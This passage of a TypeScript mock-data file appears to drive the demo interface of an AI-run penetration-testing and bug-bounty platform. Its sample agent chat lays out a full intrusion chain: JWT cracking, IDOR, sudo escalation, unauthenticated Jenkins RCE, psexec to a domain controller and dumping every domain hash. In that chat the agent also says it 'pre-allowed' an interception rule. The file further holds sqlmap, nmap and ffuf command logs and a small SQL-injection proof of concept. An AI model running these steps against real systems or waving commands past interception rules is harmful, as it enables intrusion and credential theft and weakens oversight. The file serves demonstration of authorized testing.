      tool_use_id: "c21",
      summary: "curl -s https://api.acme.com/v1/users/me -H 'Authorization: Bearer <self>' | jq '{id,role}'",
    },
    {
      seq: 4,
      worker: "mainagent",
      ts: T("2026-11-12T16:00:12Z"),
      kind: "tool_result",
      tool: "bash",
      tool_use_id: "c21",
      summary: '{ "id": 42, "role": "user" }',
      detail: "A regular user token works.",
    },
    {
      seq: 5,
      worker: "mainagent",
      ts: T("2026-11-12T16:00:30Z"),
      kind: "tool_use",
      tool: "bash",
      tool_use_id: "c22",
      summary: "echo '<jwt>' | cut -d. -f1 | base64 -d; # inspect the algorithm",
    },
    {
      seq: 6,
      worker: "mainagent",
      ts: T("2026-11-12T16:00:31Z"),
      kind: "tool_result",
      tool: "bash",
      tool_use_id: "c22",
      summary: '{"alg":"HS256","typ":"JWT"}',
      detail: "HS256 symmetric signing; a weak key can be cracked offline to forge tokens.",
    },
    {
      seq: 7,
      worker: "mainagent",
      ts: T("2026-11-12T16:01:00Z"),
      kind: "text",
      summary:
        "Two authorization bypass surfaces: (1) /v1/orders?id= is an auto-increment numeric id → typical IDOR; change the id to try reading others' orders; (2) the JWT uses HS256; try john/hashcat to crack the key → any sub can be forged to bypass authorization. I have dispatched one intent for each. Doing IDOR first is recommended (low cost, direct impact).",
    },
  ],
  3: [
    {
      seq: 1,
      worker: "user",
      ts: T("2026-11-13T15:45:00Z"),
      kind: "user",
      summary: "Got the shell; how do we attack the internal network next?",
    },
    {
      seq: 2,
      worker: "mainagent",
      ts: T("2026-11-13T15:45:05Z"),
      kind: "thinking",
      summary:
        "www-data is insufficient for internal lateral movement; check local privilege escalation first, then do alive-host discovery with the DMZ as pivot after getting root.",
    },
    {
      seq: 3,
      worker: "mainagent",
      ts: T("2026-11-13T15:45:10Z"),
      kind: "text",
      summary:
        "Escalate first: sudo -l has passwordless python3, so go straight to root. Then use the DMZ as a springboard for internal alive-host scanning (fscan), focusing on the domain controller and CI/CD servers.",
    },
    {
      seq: 4,
      worker: "user",
      ts: T("2026-11-13T21:05:00Z"),
      kind: "user",
      summary: "The internal scan found 3 hosts; Jenkins 8080 is open — promising?",
    },
    {
      seq: 5,
      worker: "mainagent",
      ts: T("2026-11-13T21:05:08Z"),
      kind: "tool_use",
      tool: "bash",
      tool_use_id: "c31",
      summary: "proxychains curl -s http://10.10.10.20:8080/script -o /dev/null -w '%{http_code}'",
    },
    {
      seq: 6,
      worker: "mainagent",
      ts: T("2026-11-13T21:05:12Z"),
      kind: "tool_result",
      tool: "bash",
      tool_use_id: "c31",
      summary: "200",
      detail: "/script is directly accessible without authentication.",
    },
    {
      seq: 7,
      worker: "mainagent",
      ts: T("2026-11-13T21:05:20Z"),
      kind: "text",
      summary:
        "Promising — the Script Console is unauthenticated and gives direct Groovy RCE. I have injected a hint for the worker to hit this box first. Once taken, watch the credentials store; it may hold domain accounts.",
    },
    {
      seq: 8,
      worker: "user",
      ts: T("2026-11-13T23:25:00Z"),
      kind: "user",
      summary: "Got the domain account; svc_deploy is in Domain Admins — go straight for the domain controller?",
    },
    {
      seq: 9,
      worker: "mainagent",
      ts: T("2026-11-13T23:25:10Z"),
      kind: "text",
      summary:
        "Yes. svc_deploy + Domain Admins = psexec straight to DC01. Run secretsdump afterward to export all domain hashes and wrap up. Note that secretsdump triggers interception rules; I have pre-allowed it for you.",
    },
    {
      seq: 10,
      worker: "user",
      ts: T("2026-11-14T00:22:00Z"),
      kind: "user",
      summary: "Target taken; summarize the attack chain.",
    },
    {
      seq: 11,
      worker: "mainagent",
      ts: T("2026-11-14T00:22:12Z"),
      kind: "text",
      summary:
        "Full kill chain:\n1. .git leak → white-box source + hardcoded credentials\n2. shop Fastjson RCE → DMZ reverse shell\n3. sudo escalation → root foothold\n4. internal discovery → DC01/FS01/Jenkins\n5. unauthenticated Jenkins → exported domain credentials svc_deploy\n6. Kerberoasting → cracked svc_sql\n7. svc_deploy ∈ Domain Admins → psexec DC01 → secretsdump all domain hashes\n\nAll four goals met; 17 findings (7 High/4 Medium/2 Low + 8 internal-chain).",
    },
  ],
};

// ── Asset test coverage (/tasks/{id}/coverage) ──
export const coverage = {
  enabled: true,
  scope_rows: 4,
  denominator: 26,
  tested: 11,
  pct: 11 / 26,
  by_type: [
    { type: "subdomain", total: 6, tested: 4 },
    { type: "service", total: 9, tested: 4 },
    { type: "endpoint", total: 8, tested: 2 },
    { type: "ip", total: 3, tested: 1 },
  ],
};

// ── Asset coverage graph (/tasks/{id}/coverage-graph) ──
export const coverageGraph = {
  nodes: [
    { key: "c:1", kind: "company", label: "Acme Corp", tested: false, in_scope: false, company_id: 1 },
    {
      key: "a:1",
      kind: "root_domain",
      label: "acme.com",
      tested: false,
      in_scope: false,
      asset_id: 1,
      domain: "acme.com",
      company_id: 1,
    },
    {
      key: "a:2",
      kind: "subdomain",
      label: "www.acme.com",
      tested: true,
      in_scope: true,
      asset_id: 2,
      domain: "www.acme.com",
      root_domain: "acme.com",
    },
    {
      key: "a:3",
      kind: "subdomain",
      label: "api.acme.com",
      tested: true,
      in_scope: true,
      asset_id: 3,
      domain: "api.acme.com",
      root_domain: "acme.com",
    },
    {
      key: "a:4",
      kind: "subdomain",
      label: "admin.acme.com",
      tested: false,
      in_scope: true,
      asset_id: 4,
      domain: "admin.acme.com",
      root_domain: "acme.com",
    },
    {
      key: "a:5",
      kind: "service",
      label: "www.acme.com",
      tested: true,
      in_scope: true,
      asset_id: 5,
      domain: "www.acme.com",
      url: "https://www.acme.com",
      port: 443,
      page_title: "Acme home",
      status_code: 200,
    },
    {
      key: "a:6",
      kind: "endpoint",
      label: "https://www.acme.com/search",
      tested: true,
      in_scope: true,
      asset_id: 6,
      url: "https://www.acme.com/search?q=",
      domain: "www.acme.com",
    },
    {
      key: "a:7",
      kind: "service",
      label: "api.acme.com",
      tested: true,
      in_scope: true,
      asset_id: 7,
      domain: "api.acme.com",
      url: "https://api.acme.com",
      port: 443,
      page_title: "API Gateway",
      status_code: 401,
    },
    {
      key: "a:8",
      kind: "endpoint",
      label: "https://api.acme.com/v1/orders",
      tested: false,
      in_scope: true,
      asset_id: 8,
      url: "https://api.acme.com/v1/orders?id=",
      domain: "api.acme.com",
    },
    {
      key: "a:9",
      kind: "service",
      label: "admin.acme.com",
      tested: false,
      in_scope: true,
      asset_id: 9,
      domain: "admin.acme.com",
      url: "https://admin.acme.com",
      port: 443,
      page_title: "Admin login",
      status_code: 200,
    },
    {
      key: "a:10",
      kind: "ip",
      label: "203.0.113.10",
      tested: true,
      in_scope: true,
      asset_id: 10,
      ip: "203.0.113.10",
      company_id: 1,
    },
  ],
  edges: [
    { src: "a:1", dst: "c:1" },
    { src: "a:2", dst: "a:1" },
    { src: "a:3", dst: "a:1" },
    { src: "a:4", dst: "a:1" },
    { src: "a:5", dst: "a:2" },
    { src: "a:6", dst: "a:5" },
    { src: "a:7", dst: "a:3" },
    { src: "a:8", dst: "a:7" },
    { src: "a:9", dst: "a:4" },
    { src: "a:10", dst: "c:1" },
  ],
};

// ── Intents/facts/findings linked to the asset in this task (/tasks/{id}/asset-refs) ──
// Broadcast board demo: exploration nodes → their anchored assets. The real backend reads exploration_anchors; the mock provides a few static entries.
const NODE_ASSETS: Record<string, number[]> = {
  fi1: [3],
  fi2: [2, 4],
  fi3: [5],
  fiRce: [4],
  fiPriv: [19],
  fiJenkins: [21],
  i1: [2],
  i7: [4],
};

export function nodeAssetsFor(nodeId: string): FindingAsset[] {
  return (NODE_ASSETS[nodeId] ?? []).flatMap((id) => {
    const asset = assets.find((candidate) => candidate.id === id);
    return asset ? [assetRef(id)] : [];
  });
}

export function assetRefsFor(_assetId: number) {
  return {
    intents: [
      { id: 12, kind: "intent", state: "done", summary: "SQL injection probing against the www.acme.com search API" },
      {
        id: 18,
        kind: "intent",
        state: "running",
        summary: "Enumerating object-level authorization bypass (IDOR) on api.acme.com",
      },
    ],
    facts: [
      {
        id: 34,
        kind: "fact",
        state: "confirmed",
        summary: "The search?q= parameter is injectable; the error echoes a MySQL syntax error",
      },
    ],
    findings: [{ id: 41, kind: "finding", state: "confirmed", summary: "[High] SQL injection www.acme.com/search?q=" }],
  };
}

// ── Workspace file manager (/workspace/*, demo: static sample tree) ──
const WS_TREE: Record<string, { name: string; dir: boolean; size: number; content?: string }[]> = {
  "": [
    { name: "t-001", dir: true, size: 0 },
    { name: "transcripts", dir: true, size: 0 },
    {
      name: "notes.md",
      dir: false,
      size: 96,
      content:
        "# Workspace notes\n\n(demo) This is a sample file in the workspace root that can be edited and saved online.\n",
    },
  ],
  "t-001": [
    { name: "i12", dir: true, size: 0 },
    { name: "recon.txt", dir: false, size: 64, content: "acme.com\nwww.acme.com\napi.acme.com\nadmin.acme.com\n" },
  ],
  "t-001/i12": [
    {
      name: "exploit.py",
      dir: false,
      size: 220,
      content:
        "#!/usr/bin/env python3\n# (demo) SQLi PoC — www.acme.com/search?q=\nimport requests\n\nr = requests.get('https://www.acme.com/search', params={'q': \"1' OR '1'='1\"})\nprint(r.status_code, len(r.text))\n",
    },
    {
      name: "response.html",
      dir: false,
      size: 180,
      content: "<!-- (demo) captured response body fragment -->\n<html><body>MySQL error near ''1'='1'</body></html>\n",
    },
  ],
  transcripts: [
    {
      name: "exp1-worker-i12.jsonl",
      dir: false,
      size: 512,
      content: "(demo) Sample raw LLM conversation log, omitted here.",
    },
  ],
};

const wsClean = (p: string) => p.replace(/^\/+|\/+$/g, "");

export function workspaceList(path: string) {
  const key = wsClean(path);
  const items = WS_TREE[key] ?? [];
  const now = Date.parse("2026-11-14T03:00:00Z");
  return {
    path: key,
    entries: items.map((it, i) => ({
      name: it.name,
      path: key ? `${key}/${it.name}` : it.name,
      dir: it.dir,
      size: it.size,
      mtime: now - i * 3_600_000,
    })),
  };
}

export function workspaceRead(path: string) {
  const key = wsClean(path);
  const slash = key.lastIndexOf("/");
  const parent = slash >= 0 ? key.slice(0, slash) : "";
  const name = slash >= 0 ? key.slice(slash + 1) : key;
  const f = (WS_TREE[parent] ?? []).find((x) => x.name === name && !x.dir);
  return { path: key, size: f?.size ?? 0, binary: false, content: f?.content ?? "" };
}

// ── Tool execution history (/commands) ──
export const commandRecords = [
  {
    id: 1,
    exploration_id: 1,
    worker: "worker-1",
    tool: "bash",
    command: JSON.stringify({ command: "curl -s 'https://www.acme.com/search?q=test'" }),
    output: "HTTP/1.1 200 OK\nContent-Length: 12034\n<html>… search results page …</html>",
    is_error: false,
    created_at: T("2026-11-03T02:10:00Z"),
  },
  {
    id: 2,
    exploration_id: 1,
    worker: "worker-1",
    tool: "bash",
    command: JSON.stringify({ command: "sqlmap -u 'https://www.acme.com/search?q=1' --batch --dbs" }),
    output: "[*] available databases [2]:\n[*] acme_prod\n[*] information_schema\nback-end DBMS: MySQL >= 5.7",
    is_error: false,
    created_at: T("2026-11-03T02:12:30Z"),
  },
  {
    id: 3,
    exploration_id: 1,
    worker: "worker-2",
    tool: "bash",
    command: JSON.stringify({
      command: "ffuf -u https://api.acme.com/FUZZ -w /opt/wordlists/common.txt -mc 200,401,403",
    }),
    output: "v1       [Status: 200]\nhealth   [Status: 200]\norders   [Status: 401]\nadmin    [Status: 403]",
    is_error: false,
    created_at: T("2026-11-03T02:15:00Z"),
  },
  {
    id: 4,
    exploration_id: 1,
    worker: "worker-2",
    tool: "bash",
    command: JSON.stringify({ command: "nmap -sV -p- 203.0.113.10" }),
    output: "PORT    STATE SERVICE VERSION\n22/tcp  open  ssh     OpenSSH 8.9\n443/tcp open  https   nginx 1.24",
    is_error: false,
    created_at: T("2026-11-03T02:18:00Z"),
  },
  {
    id: 5,
    exploration_id: 1,
    worker: "worker-1",
    tool: "bash",
    command: JSON.stringify({ command: "curl -s https://admin.acme.com/login --data 'user=admin&pass=admin123'" }),
    output: "curl: (28) Operation timed out after 10000 ms",
    is_error: true,
    created_at: T("2026-11-03T02:20:00Z"),
  },
];

// ── LLM recordings (/llm/records, /llm/records/{id}) ──
export const llmRecords = [
  {
    id: 1,
    ts: T("2026-11-03T02:10:02Z"),
    model: "claude-opus-4-8",
    profile_name: "Default",
    session_id: "exp1-worker-i12",
    task_id: "t-001",
    worker: "worker-1",
    latency_ms: 3210,
    input_tokens: 8421,
    output_tokens: 512,
    cache_read: 6000,
    cache_write: 1200,
    status: "ok",
  },
  {
    id: 2,
    ts: T("2026-11-03T02:11:40Z"),
    model: "claude-opus-4-8",
    profile_name: "Default",
    session_id: "exp1-planner",
    task_id: "t-001",
    worker: "planner",
    latency_ms: 4180,
    input_tokens: 12044,
    output_tokens: 733,
    cache_read: 9000,
    cache_write: 1500,
    status: "ok",
  },
  {
    id: 3,
    ts: T("2026-11-03T02:15:20Z"),
    model: "claude-opus-4-8",
    profile_name: "Default",
    session_id: "exp1-worker-i18",
    task_id: "t-001",
    worker: "worker-2",
    latency_ms: 2890,
    input_tokens: 7311,
    output_tokens: 421,
    cache_read: 5200,
    cache_write: 900,
    status: "ok",
  },
  {
    id: 4,
    ts: T("2026-11-03T02:16:05Z"),
    model: "claude-opus-4-8",
    profile_name: "Default",
    session_id: "exp1-worker-i18",
    task_id: "t-001",
    worker: "worker-2",
    latency_ms: 900,
    input_tokens: 7600,
    output_tokens: 0,
    cache_read: 5200,
    cache_write: 0,
    status: "error",
    error: "429 Too Many Requests (retried with backoff)",
  },
];

// Distinct tasks with counts, derived from llmRecords above (task picker).
const llmTaskCounts: Record<string, number> = {};
for (const r of llmRecords) if (r.task_id) llmTaskCounts[r.task_id] = (llmTaskCounts[r.task_id] ?? 0) + 1;
export const llmTasks: LLMTask[] = Object.entries(llmTaskCounts).map(([task_id, count]) => ({ task_id, count }));

export function llmRecordDetail(id: number, records = llmRecords) {
  const item = records.find((r) => r.id === id) ?? records[0];
  return {
    ...item,
    request_body: JSON.stringify(
      {
        model: item.model,
        system: "You are the 'executor' of an authorized penetration testing system… (omitted)",
        messages: [
          {
            role: "user",
            content:
              "Start executing this intent from the system prompt: do only it, produce only facts, stop when done.",
          },
        ],
        tools: ["bash", "insert_assets", "record_fact", "report_finding"],
      },
      null,
      2,
    ),
    response_body: JSON.stringify(
      {
        stop_reason: item.status === "error" ? "error" : "tool_use",
        content: [
          { type: "text", text: "Probe injection on search?q=; verify with an error-based payload first." },
          { type: "tool_use", name: "bash", input: { command: "curl -s 'https://www.acme.com/search?q=1%27'" } },
        ],
        usage: { input_tokens: item.input_tokens, output_tokens: item.output_tokens },
      },
      null,
      2,
    ),
    // Raw HTTP: the request contains the full tool schema dropped by the normalized view; the response is raw SSE frames.
    raw_request: JSON.stringify({
      model: item.model,
      max_tokens: 8192,
      stream: true,
      system: [
        {
          type: "text",
          text: "You are the 'executor' of an authorized penetration testing system… (omitted)",
          cache_control: { type: "ephemeral" },
        },
      ],
      messages: [
        {
          role: "user",
          content:
            "Start executing this intent from the system prompt: do only it, produce only facts, stop when done.",
        },
      ],
      tools: [
        {
          name: "bash",
          description: "Runs a shell command in the target environment and returns its output.",
          input_schema: { type: "object", properties: { command: { type: "string" } }, required: ["command"] },
        },
      ],
      thinking: { type: "enabled" },
    }),
    raw_response: [
      `event: message_start`,
      `data: {"type":"message_start","message":{"id":"msg_01mock","model":"${item.model}","usage":{"input_tokens":${item.input_tokens},"output_tokens":1}}}`,
      ``,
      `event: content_block_delta`,
      `data: {"type":"content_block_delta","index":0,"delta":{"type":"text_delta","text":"Probe injection on search?q=."}}`,
      ``,
      `event: content_block_start`,
      `data: {"type":"content_block_start","index":1,"content_block":{"type":"tool_use","id":"toolu_01mock","name":"bash"}}`,
      ``,
      `event: content_block_delta`,
      `data: {"type":"content_block_delta","index":1,"delta":{"type":"input_json_delta","partial_json":"{\\"command\\":\\"curl -s 'https://www.acme.com/search?q=1%27'\\"}"}}`,
      ``,
      `event: message_delta`,
      `data: {"type":"message_delta","delta":{"stop_reason":"tool_use"},"usage":{"output_tokens":${item.output_tokens}}}`,
      ``,
      `event: message_stop`,
      `data: {"type":"message_stop"}`,
      ``,
    ].join("\n"),
  };
}

// ── World model card (Overview tab) ──
const worldModelCounters = {
  observed: 412,
  advised: 96,
  pruned_noop: 0,
  pruned_block: 0,
  surprises: 3,
  suppressed: 11,
};
export const worldModel: TaskJepaView = {
  status: {
    mode: "shadow",
    recording: true,
    service: "closed",
    failures: 0,
    model: "demo-world-model",
    trained: true,
    timeout_ms: 800,
    transitions_written: 1840,
    transitions_dropped: 0,
    exchanges_dropped: 0,
    totals: worldModelCounters,
  },
  counters: worldModelCounters,
  calibration: {
    compared: 88,
    noop_hit: 41,
    noop_miss: 6,
    noop_false: 4,
    block_hit: 19,
    block_miss: 3,
    block_false: 2,
    uncertainty_sum: 17.6,
    surprise_sum: 12.3,
  },
  surprises: [
    {
      id: 1,
      created_at: T("2026-11-03T02:41:00Z"),
      asset_id: 2,
      actor: "worker-i3",
      endpoint: "GET /api/users",
      exchange_id: "ex-1041",
      code: "status_shift",
      surprise: 0.91,
      uncertainty: 0.12,
      node_id: null,
    },
  ],
};

// ── AutoAR programs (New task) ──
export const huntPrograms: HuntProgram[] = [
  { platform: "h1", handle: "acme", name: "Acme", in_scope: 12, paused: false },
  { platform: "ywh", handle: "example-shop", name: "Example Shop", in_scope: 2, paused: false },
  { platform: "bc", handle: "acme-legacy", name: "Acme Legacy", in_scope: 4, paused: true },
];

export function huntProgramDetail(program: HuntProgram): HuntProgramDetail {
  const domain = `${program.handle}.example.com`;
  const own = ownPrograms.get(program.handle);
  if (own) {
    return {
      ...program,
      url: own.url,
      in_scope: lines(own.in_scope),
      out_of_scope: lines(own.out_of_scope),
      scope_from: "",
      scope_read_at: Math.floor(Date.now() / 1000),
      policy_notes: lines(own.rules),
      limits: ["Denial of service or load tests."],
    };
  }
  const names = ["*", "www", "api", "admin", "app", "auth", "cdn", "docs", "mail", "pay", "shop", "status"];
  return {
    ...program,
    url: `https://example.com/${program.handle}`,
    in_scope: names.slice(0, program.in_scope).map((name) => `${name}.${domain}`),
    out_of_scope: [`blog.${domain}`, `careers.${domain}`],
    scope_from: "HackerOne",
    scope_read_at: Math.floor(Date.now() / 1000) - (program.paused ? 9 * 86400 : 600),
    policy_notes: ["Submit one bug per report."],
    limits: [
      "Denial of service or load tests.",
      "Changing anything that does not belong to this hunt's own test accounts.",
    ],
  };
}

const lines = (text: string) => text.split("\n").filter((line) => line.trim() !== "");

// addOwnProgram stores a program that was written down in New hunt, for as long as the page is open.
export function addOwnProgram(program: OwnProgram): HuntProgramRef {
  const handle = program.name.toLowerCase().replaceAll(/\W+/g, "_");
  if (huntPrograms.some((known) => known.handle === handle)) {
    throw new Error(`AutoAR has this program already: ${program.name}. Choose it from the list.`);
  }
  huntPrograms.push({
    platform: "manual",
    handle,
    name: program.name,
    in_scope: lines(program.in_scope).length,
    paused: false,
  });
  ownPrograms.set(handle, program);
  return { platform: "manual", handle, name: program.name };
}
const ownPrograms = new Map<string, OwnProgram>();

export const huntTestAccounts: HuntTestAccount[] = [
  { id: 1, host: "app.acme.example.com", login: "hunter+a", role: "user", note: "attacker", sign_in: "ok" },
  { id: 2, host: "app.acme.example.com", login: "hunter+b", role: "user", note: "victim", sign_in: "expired" },
];

// The demo reads "site,login,password,role"; AutoAR's own reader knows more.
export function importTestAccounts({ text, site, check }: { text: string; site?: string; check?: boolean }) {
  const rows = text
    .split("\n")
    .map((l, i) => ({ line: i + 1, cells: l.split(",").map((cell) => cell.trim()) }))
    .filter(({ cells }) => cells.length > 2 && cells[1] !== "login")
    .map(({ line, cells: [host, login, , role = ""] }) => ({ line, host: host || site || "", login, role, note: "" }));
  if (check) return { rows, needs_site: rows.filter((r) => !r.host).length };
  const added = rows.map(({ line: _, ...row }, i) => ({ id: huntTestAccounts.length + i + 1, ...row }));
  huntTestAccounts.push(...added);
  return { added: added.length, updated: 0, ids: added.map((a) => a.id) };
}

const automatic = { provider: "", model: "" };
const opus = { provider: "claudecode", model: "claude-opus-5-6" };
const flash = { provider: "commandcode", model: "deepseek/deepseek-v4.1-flash" };

export const agentModels: AgentModels = {
  agents: [
    ...agents.map((a) => ({
      key: a.key,
      name: a.name,
      ...automatic,
      usual: ["goals", "planner"].includes(a.key) ? opus : flash,
    })),
    { key: "dreamer", name: "Dreamer", provider: "claudecode", model: "claude-mythos-5-2", usual: opus },
  ],
  providers: [
    { id: "commandcode", name: "Command Code", ready: true, lists: true },
    { id: "vercel", name: "Vercel", ready: true, lists: true },
    { id: "zai", name: "Z.ai (GLM)", ready: false, lists: false },
    {
      id: "claudecode",
      name: "Claude Code (your plan)",
      ready: true,
      lists: false,
      note: "Your Claude plan works only in hunts that an admin started. In other hunts, and while the plan is at its limit, the automatic model takes over.",
      models: [{ id: "claude-opus-5-6" }, { id: "claude-mythos-5-2" }, { id: "claude-sonnet-5-6" }],
    },
  ],
};

export const listedModels: ListedModel[] = [
  { id: "deepseek/deepseek-v4.1-flash", context: 1_000_000 },
  { id: "deepseek/deepseek-v4.1-pro", context: 1_000_000 },
  { id: "zai/glm-5.3", context: 200_000 },
];

export const huntSchedules: HuntSchedule[] = [
  {
    id: 1,
    name: "Weekly Acme",
    starts_at: "2026-12-26T03:00",
    timezone: "Africa/Cairo",
    repeat: "weekly",
    form: { program: "Acme" },
    body: {
      platform: "h1",
      handle: "acme",
      targets: ["app.acme.example.com"],
      instructions: "",
      limits: null,
      test_account_ids: [1],
      workers: 3,
      blind: true,
      signups: false,
      description: "",
      goal: "Find an IDOR between two accounts.",
      timeout_minutes: 90,
      intercept_rules: null,
      credentials: null,
      target_gate: null,
      turbo: false,
    },
  },
];

const minutesAgo = (n: number) => new Date(Date.now() - n * 60_000).toISOString();

export const browserLinks: BrowserLink[] = [
  {
    id: 1,
    name: "attacker",
    browser: "Chrome 142 on macOS",
    linked_at: minutesAgo(95),
    last_seen: minutesAgo(1),
    connected: true,
    lent: true,
    sites: [
      { host: "app.acme.example.com", cookies: 14, authorization: true, updated_at: minutesAgo(1) },
      { host: "admin.acme.example.com", cookies: 1, authorization: false, updated_at: minutesAgo(4) },
    ],
  },
  {
    id: 2,
    name: "victim",
    browser: "Brave 142 on macOS",
    linked_at: minutesAgo(80),
    last_seen: minutesAgo(62),
    connected: false,
    lent: false,
    sites: [],
  },
];

// The browser that the demo's code links a few seconds after the dialog has opened.
export const newBrowserLink = (): BrowserLink => ({
  id: Date.now(),
  name: "second attacker",
  browser: "Edge 142 on Windows",
  linked_at: minutesAgo(0),
  last_seen: minutesAgo(0),
  connected: true,
  lent: false,
  sites: [],
});
